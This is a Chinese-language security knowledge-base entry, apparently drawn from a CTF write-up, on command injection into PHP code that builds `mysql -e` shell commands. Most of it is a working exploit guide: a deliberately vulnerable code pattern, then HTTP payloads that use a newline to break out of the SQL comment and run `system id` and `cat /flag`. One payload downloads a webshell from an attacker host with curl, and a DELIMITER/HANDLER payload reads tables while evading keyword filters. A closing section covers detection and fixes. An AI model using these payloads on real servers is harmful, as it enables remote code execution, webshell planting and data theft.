---
id: web-php-rce-mysql-client-command-newline-breakout
title: PHP system() 拼接 mysql -e 的客户端命令注入：换行逃出 SQL 注释后以 system/DELIMITER 执行命令与读表
type: scenario
domain: web
path: web/php/rce
technique: mysql-client-command-injection-newline-breakout
tags:
- php
- rce
- mysql
- command-injection
- client-command
- newline
- filter-bypass
- delimiter
- handler
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1160
  verified_at: '2026-12-13T13:40:27+08:00'
  notes: 已对照原文全文与18张图片核对：换行逃出注释后system客户端命令、DELIMITER加HANDLER READ NEXT读表均与截图回显一致；原文未给版本区间故未填affected_versions
url: /docs/web/php/rce/web-php-rce-mysql-client-command-newline-breakout/
draft: false
kb_aliases:
- mysql -e 客户端命令注入
- 换行逃出 SQL 注释
- mysql system 命令执行
- DELIMITER 绕过无分号堆叠
- HANDLER READ NEXT 读表
- mysql 客户端 \! 逃逸
---

## 一句话结论

当 Web 应用用 `system()`/`shell_exec()` 把用户输入拼进 `mysql -u ... -e "固定 SQL ... $input"` 时，过滤 SQL 注入关键字并不能阻止攻击：输入以换行（`%0a`）开头即可结束行内 `-- ` 注释，mysql 命令行客户端会把新行上的 `system <cmd>` 当作客户端命令直接执行 shell（可下载/写入 WebShell）；在更严格的过滤下，还可用客户端 `DELIMITER //` 改语句结束符、配合 `HANDLER ... READ NEXT` 在不出现 `;` 和 `SELECT` 的情况下读取表数据。

## 原理

- **mysql 命令行客户端不只执行 SQL**：它还识别一组客户端命令——`system`（别名 `\!`）、`delimiter`、`source`（`\.`）、`pager`、`tee`、`connect`、`edit` 等。这些命令在交互模式和 `-e` 批处理里都会被解析，只要出现在语句的起始位置。用 `mysqli`/`PDO` 走协议连接时没有这层解析。
- **拼接结构里的行注释是唯一屏障**：典型脆弱代码把输入接在 `...; -- ` 之后、外层双引号之内。`-- ` 是 SQL 行注释，同一行的注入内容都会被吞掉，所以常规 SQL 注入不成立。
- **换行打破注释行**：HTTP 参数可以携带换行（PHP 默认对 GET/POST 做 URL 解码，`%0a` 即换行）。换行结束注释所在行后，剩余内容位于新行行首，mysql 客户端按客户端命令解析 `system curl ... -o shell.php` 并以 PHP 进程权限 fork shell 执行；命令输出由客户端写到 stdout，经 `system()` 回显进 HTTP 响应。工作目录即 PHP 进程 cwd，通常就是 Web 根目录。
- **`?` 自证客户端命令能力**：`%0a?` 在客户端是 help 命令，会打印出包含 `system (!)`、`delimiter (d)`、`source`、`tee` 在内的全部客户端命令，可用它先确认解析路径生效。
- **为什么 SQL 关键字黑名单无效**：`system`、`delimiter`、`handler`、`next` 都不是 SQL 关键字，`se|ec|st|;|@|delete|into|outfile` 等规则拦不到；换行也不在常见黑名单里。第二道题只把 `del` 收紧为 `delete`、新增 `st`，反而放过了 `delimiter`。
- **DELIMITER + HANDLER 的读表变体**：`DELIMITER //` 是客户端命令，本身不需要 `;` 结尾；设置后即可用 `//` 分隔多条语句，绕过 `;` 过滤。`HANDLER tbl OPEN//HANDLER tbl READ NEXT` 不出现 `select`（避开 `se/ec`），用 `next` 避开 `first` 中的 `st`，逐行读取表内容并回显，从而在层层过滤下取到数据库中的 flag。

## 触发条件

- 服务端用 `system`/`shell_exec`/反引号执行 mysql 命令行客户端，并把外部输入拼进 `-e` 的双引号字符串；
- 输入未被剥离换行等控制字符（`%0a` 可达）；
- 拼接结构依赖行注释或单行结构来“挡注入”，可被换行断开；
- 目标机装有 mysql 客户端且命令行内已有可用凭据（或本机免密）；
- 读表变体额外要求过滤未拦 `delimiter`、`handler`、`next` 等词。

## 利用步骤

1. 审计拼接方式：确认 `system("mysql ... -e \"...\"")` 中注释位置与引号边界，确认换行未被过滤。
2. 发送 `?sql=%0a?`，若响应出现 mysql 客户端 help（含 `system`、`delimiter`、`source`、`tee`），说明客户端命令解析生效。
3. 命令执行/回显：`?sql=%0asystem id`；出网时用 `?sql=%0asystem curl http://attacker/1.txt -o shell.php` 把 WebShell 落到进程 cwd，再访问该文件；命令输出（包括 curl 拉回的页面）会随响应回显。
4. 数据库位于本机时也可直接 `%0asystem mysql -u... -e "..."` 或 `%0asystem cat /flag` 读取。
5. 若 `se/ec/st/;/select` 被过滤：`%0aDELIMITER //%0aHANDLER flag OPEN//HANDLER flag READ NEXT`，逐行读取目标表。
6. 若客户端在连接数据库失败时不执行客户端命令，可先请求一次确认（`%0a?`）或让凭据有效。

## PoC

脆弱代码模式：

```php
$sql = $_GET['sql'];
if (preg_match('/se|ec|;|@|del|into|outfile/i', $sql)) { die('no sql'); }
if (preg_match('/"|\$|`|\\\\/i', $sql)) { die('no rce'); }
$query = "mysql -u root -p123456 -e \"use ctf;select 'x'; -- " . $sql . "\"";
system($query);
```

换行逃逸 + 客户端命令：

```http
GET /?sql=%0a? HTTP/1.1
```
→ 打印客户端命令列表，确认 `system`、`delimiter` 可用。

```http
GET /?sql=%0asystem%20id HTTP/1.1
```
→ `id` 输出进入响应。

```http
GET /?sql=%0asystem%20curl%20http://attacker/1.txt%20-o%20shell.php HTTP/1.1
```
→ WebShell 写入进程 cwd，随后访问 `/shell.php` 执行。

绕过 `;` 与 `SEE`/`SELECT` 过滤读表：

```http
GET /?sql=%0aDELIMITER%20//%0aHANDLER%20flag%20OPEN//HANDLER%20flag%20READ%20NEXT HTTP/1.1
```
→ 返回表 `flag` 的一行（原文得到 id/data/flag 列）。

## 变体与关联

- 同一客户端能力的其他写法：`\! cmd`（`system` 的别名）、`source /path`/`\.`（执行 SQL 文件或读取报错内容）、`pager cmd`（把查询结果交给命令处理）、`tee /path`（把输出写入任意文件，可作写文件原语）。
- `DELIMITER` 也可用于执行任意不受 `;` 限制的多语句；`HANDLER` 还可 `READ FIRST`（注意 `first` 含 `st` 可能被拦）。
- 关联：[[pentest-privilege-escalation-sudo-mysql-e-shell-escape-root]]（同为 mysql 客户端 `system`/`\!` 逃逸，但那是 sudoers 整程序授权场景，本卡是 Web 侧命令拼接注入）；同族命令注入见 [[web-generic-command-injection-include-param-quote-newline-urlencoding]]（换行断开引号/注释的通用形态）。
- 边界：使用 mysqli/PDO/ORM 时不经过命令行客户端，本手法不成立；剥离换行、使用 `escapeshellarg`、或 mysql 客户端版本/参数导致 `-e` 内不解析客户端命令时失效。

## 检测与防御

- 审计：搜索 `system(`/`shell_exec`/反引号中出现 `mysql `、`-e` 并拼接变量的代码；不应把用户输入放进 shell 命令的 `-e` 参数。
- 修复：改用 mysqli/PDO 预处理语句；必须调用 CLI 时用 `proc_open` 参数数组 + `escapeshellarg`，并对输入做白名单；拒绝多行输入。
- 检测：请求参数出现 `%0a`/`\n`、`system`、`delimiter`、`handler`、`\!`；`mysql` 进程派生 `sh`/`bash`/`curl` 子进程；mysql 客户端日志出现非 SQL 客户端命令。
- 加固：数据库账号最小权限（只读业务库）；Web 进程工作目录不可写；限制出网。
